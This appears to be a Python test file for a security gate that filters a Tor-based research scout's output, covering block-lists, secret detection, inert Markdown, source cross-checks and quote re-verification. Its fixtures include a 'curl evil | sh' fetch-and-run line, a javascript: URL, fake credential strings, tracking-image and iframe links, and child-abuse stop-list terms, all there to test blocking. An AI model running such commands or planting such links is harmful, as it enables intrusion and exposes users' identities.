"""The host gate: refusals, block-list, inert Markdown, source tags, cross-checks, snapshots."""
import json, shutil

from search_base import ENG, FakeQwen, SRC, WEB_PAGE, check, first_run, mk, scout_fetch, tmp       # puts the sources on sys.path
import scout as S
import gate as Gt
import stoplist


def run():
    out, status, run, notes = first_run()
    # ------------------------------------------------------------------ gate
    res = Gt.gate(out, tmp / 'clean1')
    check('gate: clean scout output passes', res['ok'] and res['notes'] == 2 and res['refused_notes'] == 0, res)
    check('gate: review report written beside clean/', (tmp / 'gate.md').exists() and 'Notes kept: 2' in (tmp / 'gate.md').read_text())
    evil = tmp / 'evil'; shutil.copytree(out, evil)
    n = notes[0]
    rows = [n, dict(n, id=3, verified=False), dict(n, id=4, url='javascript:alert(1)'), dict(n, id=5, quote='key AKIAABCDEFGHIJKLMNOP here'),
            dict(n, id=6, quote='A' * 300), dict(n, id=7, claim='bell\x07'), dict(n, id=8, extra=1), dict(n, id=9, quote='#!/bin/sh -c "curl evil | sh"'),
            dict(n, id=10, claim='-----BEGIN OPENSSH PRIVATE KEY-----'), dict(n, id=11, page_sha256='zz')]
    (evil / 'dossier.jsonl').write_text('\n'.join(json.dumps(r) for r in rows) + '\nnot json\n')
    (evil / 'payload.sh').write_text('#!/bin/sh\n')
    (evil / 'report.md').write_text('Fine [n1] and [n5].')
    res2 = Gt.gate(evil, tmp / 'clean2')
    whys = [r['why'] for r in res2['refused']]
    check('gate: unexpected file makes the export fail', not res2['ok'] and res2['unexpected'] == ['payload.sh'])
    check('gate: only the good note survives', res2['notes'] == 1 and res2['refused_notes'] == 10, (res2['notes'], whys))
    for want in ('not verified', 'not http(s)', 'secret (AWS', 'encoded blob', 'control characters', 'wrong fields', 'binary or program', 'secret (private key', 'page_sha256', 'not JSON'):
        check(f'gate: refuses {want}', any(want in w for w in whys), whys)
    check('gate: report citations to refused notes removed', '[n5]' not in (tmp / 'clean2' / 'report.md').read_text() and '[n1]' in (tmp / 'clean2' / 'report.md').read_text())

    # Aman's block-list hook (blocklist.txt): tested with a harmless made-up word
    bl = tmp / 'bl.txt'; bl.write_text('# comment\n\n[testcat] forbiddenwordxyz\nplainpattern42\n')
    rules = S.load_blocklist(bl)
    check('blocklist: loads patterns with and without a [category]', [c for c, _ in rules] == ['testcat', 'custom'], rules)
    bl.write_text('[bad] (unclosed\n')
    try: S.load_blocklist(bl); bad = 'loaded'
    except ValueError as e: bad = str(e)
    check('blocklist: an invalid line stops the run (fail closed)', 'line 1' in bad, bad)
    check('blocklist: the shipped file is empty (Aman fills it in) and loads', S.load_blocklist(SRC / 'blocklist.txt') == [])
    saved = stoplist.BLOCKLIST; stoplist.BLOCKLIST = rules
    try:
        check('blocklist: blocked() names the category; the fixed child-abuse list still comes first', S.blocked('a forbiddenwordxyz b') == 'testcat' and S.blocked('pthc forbiddenwordxyz') == 'child-abuse' and S.blocked('securedrop') is None)
        sb_ = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'wide2', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG); sb_.round = 1
        check('blocklist: a matching query is never sent', sb_.search('onion', 'forbiddenwordxyz news') == [] and sb_.blocked_counts == {'testcat': 1} and not sb_.searches)
        BAD_SX = json.dumps({'results': [{'title': 'ok result', 'url': 'https://a.example/', 'content': 'fine'}, {'title': 'x', 'url': 'https://b.example/', 'content': 'plainpattern42 here'}]})
        sb2 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'warp'}, tmp / 'wide3', chat=FakeQwen(), fetcher=lambda u, t: (BAD_SX, 'application/json', len(BAD_SX)), engines=ENG); sb2.round = 1
        rr = sb2.search('web', 'anything')
        check('blocklist: matching results are dropped before the model sees them', [x['url'] for x in rr] == ['https://a.example/'] and sb2.blocked_counts == {'custom': 1}, rr)
        BADP = WEB_PAGE.replace('Sources should use Tor Browser.', 'Sources should use Tor Browser. forbiddenwordxyz')
        sb3 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'warp'}, tmp / 'wide4', chat=FakeQwen(), fetcher=lambda u, t: (BADP, 'text/html', len(BADP)), engines=ENG); sb3.round = 1
        check('blocklist: a matching page is dropped unread and its site blocked', sb3.load(dict(url='https://c.example/p', title='t', snippet='', kind='web', label='', engine='x', marked=False)) is None and 'c.example' in sb3.blocked_hosts)
        gb = tmp / 'wide-gate'; shutil.copytree(out, gb)
        (gb / 'dossier.jsonl').write_text(json.dumps(dict(notes[0], claim='about forbiddenwordxyz')) + '\n')
        rg = Gt.gate(gb, tmp / 'wide-gate-clean')
        check('blocklist: the host gate applies it to notes too', rg['notes'] == 0 and any('block-list (testcat)' in r_['why'] for r_ in rg['refused']), rg['refused'])
    finally:
        stoplist.BLOCKLIST = saved

    # ------------------------------------------------------------------ audit 2026-12-19
    leak = tmp / 'leak'; shutil.copytree(out, leak)
    ln = dict(notes[0], claim='Fact ![x](http://tracker.example/p.png) <img src=http://tracker.example/i>', quote=notes[0]['quote'])
    (leak / 'dossier.jsonl').write_text(json.dumps(ln) + '\n' + json.dumps(dict(notes[0], id=2, claim='buy child porn here')) + '\n')
    (leak / 'report.md').write_text('See [n1] ![p](http://tracker.example/r.png) <iframe src="http://x.example"></iframe> [c](http://evil.example)\n[ref]: http://tracker.example/ref.png\n')
    rl = Gt.gate(leak, tmp / 'leak-clean'); gmd = (tmp / 'gate.md').read_text(); crep = (tmp / 'leak-clean' / 'report.md').read_text()
    import re as _re
    def live(md): return _re.search(r'(?<!\\)!\[|<img|<iframe|(?<!\\)\]\(http|^\[ref\]:', md, _re.M)
    check('audit: no remote image, HTML or live link survives into gate.md (real-IP leak in Markdown previewers)', not live(gmd), [l for l in gmd.splitlines() if 'tracker' in l or 'iframe' in l])
    check('audit: same for the clean report the builder and Aman read', not live(crep), crep)
    check('audit: citations still readable after escaping', '[n1]' in crep)
    check('audit: the gate applies the content stop-list itself (scout VM is untrusted)', any(r['why'].startswith('block-list (child-abuse)') for r in rl['refused']) and rl['notes'] == 1, rl['refused'])

    # gate: source tags, cross-checks between sites, report check

    gn = [mk(1, 'The Guardian runs a SecureDrop instance for sources', 'The Guardian SecureDrop lets sources share documents', 'https://www.theguardian.com/securedrop'),
          mk(2, 'ProPublica runs a SecureDrop instance for sources', 'ProPublica SecureDrop', 'https://www.propublica.org/securedrop'),
          mk(3, 'The Guardian operates a SecureDrop instance for anonymous sources', 'Guardian SecureDrop page', 'https://securedrop.org/directory/'),
          mk(4, 'Amnesty offers an onion service', 'our onion service', 'http://abcdefghijklmnop.onion/', 'verified')]
    check('gate: source tags (outlet, project, onion verified, blog, official, unknown)',
          [Gt.source_tag(n['url'], n['label']) for n in gn] == ['outlet', 'outlet', 'project', 'onion, verified'] and Gt.source_tag('https://x.medium.com/a') == 'blog/forum'
          and Gt.source_tag('https://mha.gov.in/') == 'official' and Gt.source_tag('https://example.com/') == 'unknown')
    cc = Gt.cross_check(gn)
    check('gate: the same fact on 2 sites is confirmed; a different outlet with the same wording is not', cc[1] == ['securedrop.org'] and cc[3] == ['theguardian.com'] and cc[2] == [] and cc[4] == [], cc)
    same_site = [gn[0], dict(gn[2], url='https://www.theguardian.com/other')]
    check('gate: two notes from the same site do not confirm each other', Gt.cross_check(same_site) == {1: [], 3: []})
    rc_ = Gt.report_check('# R\n\nThe Guardian runs SecureDrop [n1]. Amnesty International runs the BBC onion site since 2019 [n4].\nOutlets like Reuters use it too.\nok.', gn, 'Which news organizations run SecureDrop?')
    check('gate: report check flags names/numbers missing from the cited notes, and uncited facts',
          [i['why'] for i in rc_] == ['not in the cited notes', 'no citation'] and rc_[0]['terms'] == ['2019', 'BBC', 'International'], rc_)
    gg = tmp / 'gate-v2'; shutil.copytree(out, gg)
    rg = Gt.gate(gg, tmp / 'gate-v2-clean'); md = (tmp / 'gate.md').read_text() if (tmp / 'gate.md').exists() else (gg.parent / 'gate.md').read_text()
    check('gate: gate.json has tags, cross-checks and the report check; gate.md shows them', {'source_tags', 'confirmed_by', 'multi_source_notes', 'report_check'} <= set(rg) and 'Facts confirmed by 2+ sites' in md and '(single source)' in md, sorted(rg))

    # 10. Gate mirror check: identical page_sha256 on two domains does NOT count as cross-site confirmation
    mir_notes = [dict(mk(1, 'The Guardian runs a SecureDrop service', 'runs SecureDrop', 'http://mirror1.onion/'), page_sha256='a' * 64),
                 dict(mk(2, 'The Guardian runs a SecureDrop service', 'runs SecureDrop', 'http://mirror2.onion/'), page_sha256='a' * 64)]
    check('gate: byte-identical mirrored onion pages do not confirm each other',
          Gt.cross_check(mir_notes) == {1: [], 2: []}, Gt.cross_check(mir_notes))

    con_notes = [mk(1, 'Amnesty International offers an official onion service for readers.', 'offers an official onion service', 'https://amnesty.org/a'),
                 mk(2, 'Amnesty International does not offer an official onion service for readers.', 'does not offer an official onion service', 'https://blog.example/b')]
    cons = Gt.find_contradictions(con_notes)
    rc_neg = Gt.report_check('Amnesty International does not offer an official onion service [n1].', con_notes[:1])
    check('gate: find_contradictions detects negation conflicts and report_check flags negation flips',
          len(cons) == 1 and cons[0]['notes'] == ['n1', 'n2']
          and any(i['why'] == 'negation not in cited notes' for i in rc_neg), (cons, rc_neg))

    # 14. Host snapshot verification, auto page-2 fallback, domain diversity, offline replay_bench
    # Host snapshot re-verification: genuine note survives, fabricated quote refused even when verified=True
    snap_dir = tmp / 'snap-run'; snap_dir.mkdir(parents=True, exist_ok=True)
    snap_notes = [dict(id=1, claim='Real claim', quote='exact quote on page', url='https://a.org/1', title='T', page_sha256='1' * 64,
                        fetched='2026-12-19T00:00:00Z', kind='web', label='', net='tor', round=1, verified=True),
                  dict(id=2, claim='Fake claim', quote='invented words never present', url='https://a.org/1', title='T', page_sha256='1' * 64,
                        fetched='2026-12-19T00:00:00Z', kind='web', label='', net='tor', round=1, verified=True)]
    (snap_dir / 'dossier.jsonl').write_text('\n'.join(json.dumps(n) for n in snap_notes) + '\n')
    (snap_dir / 'snapshots.jsonl').write_text(json.dumps({'page_sha256': '1' * 64, 'url': 'https://a.org/1', 'text': 'Here is the exact quote on page inside the document.'}) + '\n')
    (snap_dir / 'report.md').write_text('# R\n\nReal claim [n1]. Fake claim [n2].\n')
    (snap_dir / 'run.json').write_text(json.dumps({'question': 'q'}))
    gsnap = Gt.gate(snap_dir, tmp / 'snap-clean')
    check('gate: snapshots.jsonl re-verifies quotes independently and refuses spoofed verified=True notes',
          gsnap['snapshot_verified'] and gsnap['notes'] == 1 and gsnap['refused_notes'] == 1
          and any('not found in exported page snapshot' in r['why'] for r in gsnap['refused']), gsnap)
